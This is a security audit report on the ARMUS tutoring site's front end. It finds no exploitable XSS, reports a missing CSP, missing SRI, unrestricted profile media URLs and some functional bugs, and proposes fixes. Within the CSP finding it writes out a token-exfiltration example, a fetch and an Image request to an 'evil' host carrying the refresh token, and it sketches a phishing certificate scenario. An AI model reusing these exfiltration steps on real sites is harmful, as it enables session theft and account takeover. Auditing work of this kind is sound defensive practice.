# ARMUS website front end: XSS / DOM / CSP / redirect audit (PREFIX XSS)

Scope: every root `*.html`, every root `*.js`, `blog/`. Static reading only. I listed every `${...}` inside an inline script or root JS file with a small offline scanner, then read by hand each innerHTML/outerHTML/insertAdjacentHTML/document.write that it flagged, plus every href/src sink.

Bottom line: output escaping is thorough. I found no exploitable stored, reflected or DOM XSS. The real exposure is the missing CSP and the third-party scripts (XSS-1). The rest are lower-severity URL-trust and functional bugs.

## Findings

### XSS-1: No script CSP, no SRI on the Supabase CDN script, and an unpinned third-party script (meet.jit.si) runs in the origin that holds every session's refresh token
- Severity / confidence: medium / high (for the code facts)
- Where:
  - `vercel.json:20`: `{ "key": "Content-Security-Policy", "value": "frame-ancestors 'none'" }`. This is the whole CSP. There is no `script-src`, `connect-src`, `img-src`, `object-src` or `base-uri`.
  - 31 pages, for example `admin.html:3077`, `dashboard.html:3141`, `login.html:290`, `class.html:527`: `<script src="https://cdn.jsdelivr.net/npm/@supabase/supabase-js@2.112.3/dist/umd/supabase.min.js"></script>`. The version is pinned, but the tags have no `integrity` or `crossorigin`. No `integrity=` exists anywhere in the repo.
  - `class.html:535`: `<script src="https://meet.jit.si/external_api.js"></script>`. It has no version and no SRI, and it is a mutable file controlled by a third party. It loads on every visit to class.html, before any gate, so it also runs for admins who open a booking link.
  - `supabase-config.js:4`: `supabase.createClient(URL, ANON_KEY)` with default options, so supabase-js keeps the session (access token **and refresh token**) in `localStorage` (`sb-rwdxubadjbwdsmrmgmkr-auth-token`). Any script on the origin can read it.
- Problem: the origin trusts two external hosts to deliver code, without integrity checks, and there is no CSP behind them. If either host is compromised, the code runs on armus.com.tr. meet.jit.si can also simply change `external_api.js` at any time. The injected code can read the localStorage refresh token, which gives a long-lived account takeover that survives a password change until the refresh token is revoked. It can also call Supabase as the victim, including as an admin, because admin.html loads the same CDN script. Nothing stops exfiltration either: with no `connect-src` or `img-src`, `fetch('https://evil/…'+token)` or `new Image().src=…` works. The CSP also adds no defense-in-depth for any future escaping slip, which matters because the code base builds HTML through ~250 template-literal `innerHTML` sites.
- Scenario: meet.jit.si's `external_api.js` is replaced, either by a compromise or by a malicious change upstream. Every student or teacher who opens `class?booking=…` for a lesson, and any admin who follows a booking link there, runs the new code. It reads `localStorage['sb-rwdxubadjbwdsmrmgmkr-auth-token']` and posts the refresh token off-site. The attacker then mints sessions for those users, admins included, at will.
- Note, not verifiable offline: meet.jit.si has published restrictions on embedding its public service in third-party sites, including a time limit on embedded calls and a sign-in requirement to create rooms. Check this against the live lesson flow. The long-term fix is self-hosted Jitsi or JaaS, which also removes this script dependency.
- Fix:
  1. Self-host the Jitsi wrapper. Copy a reviewed `external_api.js` into the repo, for example `/vendor/jitsi-external-api.js`, and load it from `'self'`. It only builds the iframe, so it can be pinned and updated on purpose.
  2. Add SRI to every supabase-js tag: `<script src="…/supabase-js@2.112.3/dist/umd/supabase.min.js" integrity="sha384-<hash of that exact file>" crossorigin="anonymous"></script>`. Alternatively, self-host that file too.
  3. Ship a real CSP in `vercel.json`. Step 1 is deployable today and still allows the existing inline code:
     `default-src 'self'; script-src 'self' 'unsafe-inline' https://cdn.jsdelivr.net; object-src 'none'; base-uri 'none'; form-action 'self'; frame-src https://meet.jit.si; connect-src 'self' https://rwdxubadjbwdsmrmgmkr.supabase.co wss://rwdxubadjbwdsmrmgmkr.supabase.co; img-src 'self' data: blob: https://rwdxubadjbwdsmrmgmkr.supabase.co; media-src 'self' blob: https://rwdxubadjbwdsmrmgmkr.supabase.co; style-src 'self' 'unsafe-inline' https://fonts.googleapis.com; font-src 'self' https://fonts.gstatic.com; frame-ancestors 'none'`
     Add `https://meet.jit.si` to `script-src` only until step 1 is done. The `connect-src` and `img-src` limits block token exfiltration even if script does get in.
     Step 2 removes `'unsafe-inline'` from `script-src`. That needs the inline code moved first:
     - 32 pages have inline `<script>` blocks.
     - 49 pages, blog included, use `onload="this.onload=null;this.rel='stylesheet'"` on the font preload `<link>`. Replace it with a plain `<link rel="stylesheet">`.
     - `teacher.html:985`, `teacher.html:1022` (`onclick="trialLesson()"`, `onclick="bookLesson()"`), `class.html:716`, `admin.html:5351` and `withdrawal-receipt.js:65` have inline `onclick=` handlers. Replace them with `addEventListener`.
     - Then use file scripts or `'sha256-…'` hashes.

### XSS-2: Profile photo, intro video and certificate URLs may point at any https host
- Severity / confidence: low / high
- Where: `i18n.js:2537-2547` (`armusSafeUrl`) only requires `^https?://` with no quote, angle bracket, backtick or whitespace. The DB constraints `profiles_photo_url_safe`, `profiles_video_url_safe` and `profiles_certificate_file_url_safe` (`migration_60.sql:37-47`) only require `^https://`. Sinks:
  - `admin.html:3236` `<img src>`, `admin.html:3336` `<a href>` (the certificate link), `admin.html:3362` `<video src>`
  - `teacher.html:1158/1163/1165`, which also sets `og:image` at 1147-1155
  - `teachers.html:1213`, `favorites.html:469`, `mesajlar.html:1342/1393/1521`, `my-lessons.html:1691`, `student-dashboard.html:2176`, `settings.html:814`, `auth.js:394`
  
  Real uploads always land in `…/storage/v1/object/public/teacher-uploads/<user id>/…` (`apply-teacher.html:1300-1315`, `settings.html:1011-1021`). Messages already enforce the equivalent prefix rule for `attachment_url` (`migration_124.sql:170-175`); profiles do not.
- Problem: this is not script execution. The quote and scheme rules hold, and I found no `style`/`url()` sink. But a user can still point their media at a server they control:
  - Every viewer's browser fetches from that host, which leaks their IP and user agent. That includes admins reviewing an application and every student browsing teachers.html or teacher.html.
  - The "Sertifika · dosya" link that the admin opens to verify an applicant can point off-platform. The applicant can swap the document after approval, or serve a phishing page.
- Scenario: an applicant sets `certificate_file_url` to `https://evil.example/cert.pdf`, either via `armusUpdateOwnProfile` or a direct PostgREST update. The admin opens the application, the `<img>`/`<video>` beacons fire, and the admin clicks the certificate link. The attacker serves a convincing PDF until approval, then changes it.
- Fix: tie each column to the user's own storage folder, as migration_124 does for messages:
  ```sql
  alter table profiles drop constraint if exists profiles_photo_url_safe;
  alter table profiles add constraint profiles_photo_url_own_upload check (
    photo_url is null or (
      left(photo_url, length('https://rwdxubadjbwdsmrmgmkr.supabase.co/storage/v1/object/public/teacher-uploads/' || id::text || '/'))
        = 'https://rwdxubadjbwdsmrmgmkr.supabase.co/storage/v1/object/public/teacher-uploads/' || id::text || '/'
      and position('..' in photo_url) = 0 and photo_url !~ '[\s"''<>`]')) not valid;
  -- same for video_url and certificate_file_url; check existing rows, then:
  alter table profiles validate constraint profiles_photo_url_own_upload;
  ```
  Optionally, also make `armusSafeUrl` accept only that Storage origin for user media. Keep the `avatars/` branch for demo teachers.

### XSS-3: A push-notification click navigates whatever ARMUS tab is open, including a live lesson
- Severity / confidence: medium (functional) / high
- Where: `sw.js:25-37`
  ```js
  self.clients.matchAll({ type: "window", includeUncontrolled: true }).then(clientsArr => {
    for (const client of clientsArr) {
      if (client.url.startsWith(self.location.origin) && "focus" in client) {
        client.navigate(url);
        return client.focus();
  ```
- Problem: the handler takes the first same-origin window, which in Chrome is the most recently focused one, and navigates it to the notification URL. It never checks whether that tab is `class` (a live Jitsi call) or a page with unsaved input, such as apply-teacher, a message draft or a review. There is a second bug: with `includeUncontrolled: true`, the first match can be a tab not controlled by this worker, for example one opened before the worker was registered. `WindowClient.navigate()` rejects there, the promise is not awaited, and the click only focuses that tab without ever opening the target.
- Scenario: a teacher is mid-lesson in `class?booking=…` and gets the "new booking" push (`send-push-notification`, url `…/dashboard.html?panel=bookings`). They click the notification, the lesson tab navigates to the dashboard and the Jitsi call drops for both sides.
- Fix: first look for a client whose URL already equals the target; if one exists, `focus()` it and return. Otherwise `return self.clients.openWindow(url)`. Never `navigate()` an existing client, or at least skip clients whose pathname is `/class` or `/class.html`. If `navigate` is kept, `await` it and fall back to `openWindow` on rejection.

### XSS-4: The chat bubble is shown but can never work on the 24 blog articles and on 404.html
- Severity / confidence: low (functional) / high
- Where: `i18n.js:2705-2945` builds the widget on every page except admin (`i18n.js:2730`). The send handler bails out at `i18n.js:2900-2903` (`if (typeof armusSupabase === "undefined") { addMessage("error", "…lütfen sayfayı yenile.") }`). All 24 `blog/*.html` load only `../i18n.js?v=49` (for example `blog/toefl-vs-ielts.html:338`), and `404.html:219` loads only `i18n.js`. None of them loads supabase-js or `supabase-config.js`.
- Scenario: a visitor reading a blog article opens the floating "ask ARMUS" bubble and asks a question. They always get "Sohbet şu anda kullanılamıyor, lütfen sayfayı yenile", and reloading never helps.
- Fix: either load the supabase-js and `../supabase-config.js` tags on blog pages and 404, or skip `buildWidget()` when `armusSupabase` is not defined.

### XSS-5: The admin "uphold technical report" warning uses a fixed 25-minute threshold, which is wrong for 25-minute trials
- Severity / confidence: low (functional) / high
- Where: `admin.html:4887`: `report.type === "technical" && report.techSide === "teacher" && (report.minutesHeld ?? 0) < 25 && !confirm("Doğrularsan bu ders iptal edilir, öğrenciye ders hakkı olarak iade edilir ve öğretmene ödenmez …")`. The live rule is `migration_140.sql:257-258`: refund only when `minutes_held * 2 < duration_minutes`, so under 13 of a 25-minute trial.
- Scenario: a 25-minute trial has a teacher-side technical report with 15 minutes held. The admin is warned that the lesson will be cancelled, refunded and not paid, but the database does neither. The reverse case is also wrong: the admin may decide to uphold or dismiss based on the wrong consequence.
- Fix: look up the booking (`armusAdminBookings.find(b => b.id === report.bookingId)`) and use `(report.minutesHeld ?? 0) * 2 < (booking?.durationMinutes || 50)`, the same expression as the trigger.

### XSS-6: my-lessons shows "/ 50 dakika" next to the price of a 25-minute trial
- Severity / confidence: low (functional) / high
- Where: `my-lessons.html:1717`: `₺${booking.price} ${armusT("booking.perLesson", "/ 50 dakika")}`. `booking.durationMinutes` is available from `bookings.js:115`, and the 25-minute string exists as `booking.per25` (`i18n.js:1659`).
- Scenario: a student books the half-price 25-minute trial. Their lesson list says "₺X / 50 dakika", which suggests they paid for a 50-minute lesson.
- Fix: `${booking.durationMinutes === 25 ? armusT("booking.per25", "/ 25 dakika") : armusT("booking.perLesson", "/ 50 dakika")}`.

## Checks with nothing found
- **Check 1, admin.html:** read every one of the 73 HTML sinks. They cover:
  - teacher cards, the pending-change diff, availability and languages JSON
  - bookings, students, messages and edit/delete history, attendance, withdrawals, support tickets, teacher and message reports, payments and chargeback evidence, fraud flags
  - disputes, flagged reviews, testimonials, admin log, client error log, cities, pulse, digest, waiting tile, palette

  Every user-controlled value goes through `armusEscapeHtml`. Status, type and reason values that reach `class`/`data-*` attributes unescaped are DB `check`-constrained enums or UUIDs.
- **Check 1, dashboard.html:** read all 36 sinks: student groups and notes, reviews, support threads, agenda, calendar tooltips, digest, reschedule slots. All escaped; the hash and `?panel=` values are passed through `CSS.escape`.
- **Check 1, other pages:** student-dashboard, my-lessons, mesajlar, teacher, teachers, favorites, booking, class, settings, apply-teacher, register, index testimonials and seviye-testi are all escaped or use textContent. This covers vocab entries written by teachers, review text, bio and about (textContent at `teacher.html:1445`), languages, file names and dispute subjects.
- **Check 1, shared JS:** auth.js, attendance.js, reviews.js, reschedule.js, i18n.js (chat widget), withdrawal-receipt.js and home-kinetic.js. No unescaped user data reaches HTML.
- **Check 1, i18n:** string placeholders are filled with already-escaped values. `String.replace` `$`-patterns in names can only duplicate trusted or escaped text, never unescaped user data.
- **Check 1, armusApplyTranslations:** the innerHTML round-trip of `data-tr-text` only re-applies static markup or already-escaped serialized text.
- **Check 1, script.js:** `script.js:189` builds `teacher.tags` unescaped, but only from the static `TEACHERS` demo data. `marketplace.js:231` concatenates into a new array and never mutates it.
- **Check 1, mesajlar.html:** the local `escapeHtml` (`mesajlar.html:1582`) does not escape quotes, but every use is in a text node, never in an attribute.
- **Check 1, i18n escaping:** no i18n string containing markup or entities is passed through `armusEscapeHtml` (which would show visible `&amp;`/`<b>`), and none is assigned via textContent.
- **Check 2:** every `src=`/`href=` built from user data goes through `armusSafeUrl` or `encodeURIComponent`. Quote and angle-bracket breakout is blocked, and `javascript:`, `data:` and `vbscript:` are rejected. There is no CSS `url()` or `style` sink with user data. Chat attachments are limited to the conversation's own storage prefix (`migration_124.sql`) and the `messages_attachment_url_safe` constraint. Bios are not linkified.
- **Check 3:** login and register `?next=` both go through `armusSafeNextUrl` (`auth.js:42-52`). It is same-origin only and http(s) only; `//evil`, `/\evil` and `javascript:` are all rejected. Teachers and admins ignore `next`.
- **Check 3:** `class.html` builds its login link from `encodeURIComponent(location.href)`. The payment redirect goes to the server-issued `data.paymentPageUrl`. The only `window.open` is the withdrawal receipt: about:blank, the user's own escaped data. There are no `postMessage` listeners.
- **Check 3:** `teacher.html`'s `?payment=success&type=package&quantity=` result box can be spoofed through the URL, but it only injects a `Number()` into escaped text. It is a UI spoof, not a flaw.
- **Check 4:** the jsdelivr script is pinned to an exact version, `2.112.3`. Framing is blocked by `X-Frame-Options: DENY` plus `frame-ancestors 'none'`. The `Referrer-Policy` keeps booking ids out of third-party referers.
- **Check 5, URL values:**
  - `booking.html` validates `?date=`/`?time=` with regexes before using them in selectors (`booking.html:1542-1548`).
  - `dashboard.html:3255` passes the hash through `CSS.escape`.
  - `class.html`, `mesajlar.html` and `my-lessons.html` only use URL ids in Supabase filters or in equality comparisons.
  - `teachers.html` only puts `?q=` into an input value.
- **Check 5, web storage:**
  - `armusLang` is only compared to `"en"`.
  - Favorites are only used as ids for lookups and in `data-fav` with fetched ids.
  - `armusPendingLevelTest` is only sent as RPC arguments.
  - The announcement-dismissal, check-in, LT_SEEN and milestone keys are only used in equality or `includes` checks.
  - Level-test results are computed in memory, not read from storage.
- **Check 5, service worker:** `sw.js` has no `fetch` handler and caches nothing, so no authenticated page or response is stored. Push payload URLs are built server-side (`send-push-notification` uses `SITE_URL/...`).
- **Other:** teacher-controlled `pending_changes` cannot smuggle extra columns into the admin's approve spread (`admin.html:3452-3470`), because the DB allows only the listed keys (`schema.sql:943-948`). Every client-error-log field is escaped in admin.
